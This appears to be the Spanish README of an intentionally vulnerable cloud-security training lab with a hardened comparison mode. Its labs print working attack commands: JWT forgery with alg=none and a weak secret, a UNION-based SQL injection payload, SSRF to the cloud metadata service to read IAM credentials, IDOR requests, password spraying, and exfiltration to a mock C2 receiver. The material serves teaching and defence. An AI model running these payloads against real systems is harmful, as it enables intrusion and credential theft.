# CloudSec Lab — laboratorio de microservicios para practicar seguridad

Aplicación de microservicios **deliberadamente configurable como insegura** para aprender
seguridad en la nube haciendo. El mismo código corre en dos modos:

| Modo | Qué hace | Para qué sirve |
|---|---|---|
| `vulnerable` | Activa misconfiguraciones clásicas (JWT débil, IDOR, SQLi, SSRF, PAN en logs...) | Practicar explotación y ver qué detectan las herramientas |
| `hardened` | Los mismos endpoints con los controles bien aplicados | Contrastar, validar que las defensas funcionan y reintentar los ataques |

Corre igual en tu máquina (Docker Compose) o en una VM de **AWS, Azure o GCP**,
lo que lo hace ideal para los labs de la sección *Cloud Security* del roadmap.

## Arquitectura

```
                        ┌──────────────────────────────────────────────┐
  Internet ──8080────▶  │  frontend (nginx)                            │
                        │   └─ /api/<servicio>/ ──▶ red interna        │
  (puertos directos     │                                              │
   para labs de         │   auth :8001 ── login, registro, JWT         │
   firewall) ─────────▶ │   users :8002 ── perfiles (IDOR)             │
   8001-8005            │   catalog :8003 ── productos (SQLi, SSRF)    │
                        │   orders :8004 ── pedidos (IDOR, BOLA)       │
                        │   payments :8005 ── pagos (PAN en logs)      │
                        │                                              │
                        │   [perfil sim] sim (scripts de ataque)       │
                        │   [perfil sim] c2-receiver :9000             │
                        └──────────────────────────────────────────────┘
```

## Quickstart

```bash
cd lab
cp .env.example .env          # en modo vulnerable funciona tal cual
docker compose up --build -d
docker compose ps             # los 6 servicios deberían estar healthy
```

Abre **http://localhost:8080** y entra con `alice:alice123` (o `admin:admin123`, `bob:bob123` —
credenciales débiles a propósito).

Reset completo del lab (borra datos y vuelve a sembrar):

```bash
docker compose down -v && docker compose up --build -d
```

Cambiar a modo endurecido:

```bash
# edita .env: SECURITY_MODE=hardened  (y deja un JWT_SECRET de 32+ chars)
docker compose up -d
```

## Usuarios semilla

| Usuario | Contraseña | Rol | ID |
|---|---|---|---|
| admin | `admin123` | admin | 1 |
| alice | `alice123` | user | 2 |
| bob | `bob123` | user | 3 |

## Matriz de vulnerabilidades

| Servicio | Vulnerabilidad | Dónde | Referencia |
|---|---|---|---|
| auth | Secreto JWT débil (`secret123`), acepta `alg=none`, tokens de 30 días | `/login`, verificación | CWE-798, OWASP A07 |
| auth | Credenciales en texto plano en los logs | `docker compose logs auth` | OWASP A09 |
| auth | Errores verbosos (enumeración de usuarios), sin lockout | `/login` | OWASP A07 |
| auth | Mass assignment: `{"role":"admin"}` en registro | `/register` | OWASP A01 |
| users | IDOR: leer perfil de cualquier usuario | `GET /users/{id}` | OWASP A01 (BOLA) |
| users | Listado de usuarios sin rol admin | `GET /users` | OWASP A01 (BFLA) |
| catalog | SQLi UNION-based contra tabla `secrets` | `GET /search?q=` | OWASP A03 |
| catalog | SSRF sin restricciones (metadata, red interna) | `GET /fetch?url=` | OWASP A10 |
| orders | IDOR en pedidos + listado global | `GET /orders/{id}`, `/orders` | OWASP A01 |
| orders | Endpoint interno de status sin autenticación | `PUT /orders/{id}/status` | OWASP A01 |
| payments | PAN completo + CVV en logs | `docker compose logs payments` | PCI DSS / OWASP A09 |
| payments | Webhook sin firma (cualquiera marca pedidos como pagados) | `POST /webhook` | OWASP A07 |
| todos | CORS `*`, puertos internos expuestos directamente | red/config | misconfiguración cloud |

---

## Labs progresivos (hazlos en orden)

Cada lab indica: objetivo → comandos → qué observar → cómo se mitiga.
Ejecuta los ataques desde el contenedor de simulaciones o con `curl` desde tu máquina.

> **Convención:** los comandos con `sim` corren dentro de la red Docker;
> los `curl` apuntan a `localhost` desde fuera.

### L1 — Reconocimiento (escaneo de puertos)

**Objetivo:** generar y observar el patrón de un escaneo; entender la superficie expuesta.

```bash
docker compose --profile sim run --rm sim port_scan.py
docker compose --profile sim run --rm sim port_scan.py --hosts frontend --ports 1-1024 --fast
```

**Observa:** qué puertos responden (8001-8005 no deberían ser accesibles desde Internet en
un despliegue serio — eso lo arreglarás con firewalls en los labs de nube).

### L2 — Fuerza bruta y lockout

```bash
# vulnerable: encuentra admin:admin123 sin ningún freno
docker compose --profile sim run --rm sim brute_force.py --user admin

# modo spraying (1 password x muchos usuarios, evade lockouts simples)
docker compose --profile sim run --rm sim brute_force.py --spray

# mira los eventos generados
docker compose logs auth | grep auth.login.fail
```

**Luego:** cambia a `SECURITY_MODE=hardened`, reinicia y repite — verás HTTP 429 (lockout).

### L3 — Ataques a JWT

```bash
# 1) Login normal y decodifica el token (https://jwt.io o base64)
TOKEN=$(curl -s -X POST localhost:8001/login -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"alice123"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')

# 2) alg=none: forja un token de admin SIN conocer el secreto
#    header  = {"alg":"none","typ":"JWT"}  ->  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
#    payload = {"sub":"1","username":"admin","role":"admin"}  (base64url, sin firma)
NONE_TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwidXNlcm5hbWUiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9."
curl -s localhost:8002/users -H "Authorization: Bearer $NONE_TOKEN"

# 3) secreto débil: firma tu propio token con "secret123"
python3 -c 'import jwt; print(jwt.encode({"sub":"1","username":"admin","role":"admin"}, "secret123", algorithm="HS256"))'
```

**Mitiga:** en hardened, `alg=none` se rechaza y el secreto es fuerte → ambos ataques fallan.

### L4 — IDOR / BOLA (Broken Object Level Authorization)

```bash
# con el token de alice (id=2), lee el perfil de admin (id=1) y el pedido de otro
curl -s localhost:8002/users/1 -H "Authorization: Bearer $TOKEN"
curl -s localhost:8004/orders/1 -H "Authorization: Bearer $TOKEN"
curl -s localhost:8004/orders -H "Authorization: Bearer $TOKEN"   # lista TODOS los pedidos
```

**Mitiga:** hardened devuelve 403/404. Lección clave: la autorización se valida **por recurso**
en cada petición, comparando el `sub` del token con el dueño del recurso.

### L5 — Inyección SQL

```bash
# búsqueda normal
curl -s 'localhost:8003/search?q=mouse'

# UNION-based SQLi: extrae la tabla oculta `secrets`
curl -s 'localhost:8003/search?q=%27%20UNION%20SELECT%20id,%20flag,%20note,%200%20FROM%20secrets--%20-'
```

**Observa:** la flag `FLAG{union_sqli_funciona}` y la "clave" filtrada.
En hardened, la consulta parametrizada devuelve `[]` para el mismo payload.

### L6 — SSRF al servicio de metadata (IMDS)

```bash
# local: alcanza servicios internos que no deberían ser accesibles
curl -s 'localhost:8003/fetch?url=http://auth:8001/healthz'

# con el script (preparado para AWS/Azure/GCP):
docker compose --profile sim run --rm sim ssrf_metadata.py
```

**En la nube** esto lee `http://169.254.169.254/latest/meta-data/` — incluidas las
**credenciales IAM temporales** de la VM. Es la técnica de brechas reales (p. ej. Capital One).
Las guías de `docs/` tienen el lab completo por nube, incluido por qué **IMDSv2** lo mitiga.

### L7 — Datos sensibles en logs (payments)

```bash
# paga algo y revisa los logs
curl -s -X POST localhost:8005/pay -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"order_id":2,"card_number":"4111111111111111","cvv":"123","amount":99.99}'

docker compose logs payments | grep payments.process
# vulnerable: card=4111111111111111 cvv=123   <- PAN completo en logs (violación PCI DSS)
# hardened:   card=****1111
```

### L8 — Webhook sin firma

```bash
# vulnerable: cualquiera marca pedidos como pagados
curl -s -X POST localhost:8005/webhook -H 'Content-Type: application/json' -d '{"order_id":3}'

# hardened: exige HMAC-SHA256 del cuerpo con WEBHOOK_SECRET
BODY='{"order_id":3}'
SIG=$(python3 -c "import hmac,hashlib;print(hmac.new(b'TU_WEBHOOK_SECRET',b'$BODY',hashlib.sha256).hexdigest())")
curl -s -X POST localhost:8005/webhook -H "Content-Type: application/json" -H "X-Signature: $SIG" -d "$BODY"
```

### L9 — Exfiltración de datos

```bash
# levanta el receptor C2 falso y exfiltra "datos" hacia él
docker compose --profile sim up -d c2-receiver
docker compose --profile sim run --rm sim exfil_sim.py --chunks 12

# observa la reconstrucción de los datos en el C2
docker compose logs c2-receiver
```

**Qué practicar en la nube:** egress filtering (la VM solo debería poder salir a destinos
necesarios), alertas por volumen de salida anómalo.

### L10 — Modo hardened: repite todo

Cambia `SECURITY_MODE=hardened` en `.env`, `docker compose up -d` y **repite L2-L9**.
Cada ataque debería fallar: ese contraste es la mejor forma de entender cada control.

---

## Labs por nube

| Guía | Contenido |
|---|---|
| [docs/labs-aws.md](docs/labs-aws.md) | EC2, Security Groups como firewall, IMDSv1→IMDSv2, CloudTrail/GuardDuty |
| [docs/labs-azure.md](docs/labs-azure.md) | Azure VM, NSG, IMDS con header, Activity Log / Defender for Cloud |
| [docs/labs-gcp.md](docs/labs-gcp.md) | GCE, reglas de firewall VPC por tags, metadata con header, Audit Logs / SCC |

**Infraestructura como código:** [terraform/](terraform/) contiene un módulo por nube que
levanta la VM, el firewall, la identidad de la máquina y la config de metadata. Las
misconfiguraciones de los labs son **variables** (`open_app_ports`, `imdsv2_required`):
las activas con `terraform apply -var=...` en vez de hacer clics en la consola.

**Automatización (CI/CD):** workflows de GitHub Actions incluidos — validación en cada
push, despliegue on-demand por nube con autenticación OIDC y destroy nocturno anti-costos.
Setup (una sola vez por nube) en [docs/ci-cd.md](docs/ci-cd.md).

## Estructura

```
lab/
├── docker-compose.yml      # orquestación + redes (edge/internal) + perfil sim
├── .env.example            # SECURITY_MODE y secretos
├── frontend/               # SPA + nginx (gateway /api/*)
├── services/
│   ├── auth/               # JWT, registro, lockout
│   ├── users/              # perfiles (IDOR/BOLA)
│   ├── catalog/            # productos (SQLi + SSRF)
│   ├── orders/             # pedidos (IDOR, endpoint interno)
│   └── payments/           # pagos (PAN en logs, webhook)
├── simulations/            # port_scan, brute_force, ssrf_metadata, traffic_gen, exfil_sim, receiver
├── terraform/              # IaC por nube: aws/, azure/, gcp/ (firewall e IMDS como variables)
└── docs/                   # guías de labs por nube + ci-cd.md (GitHub Actions)
```

## Aviso

Este laboratorio es **intencionalmente vulnerable**. Úsalo solo en entornos que controles
(cuentas de nube propias, idealmente de laboratorio/desechables), nunca lo expongas a
Internet con datos reales y destruye los recursos al terminar (ver "Limpieza" en cada guía).
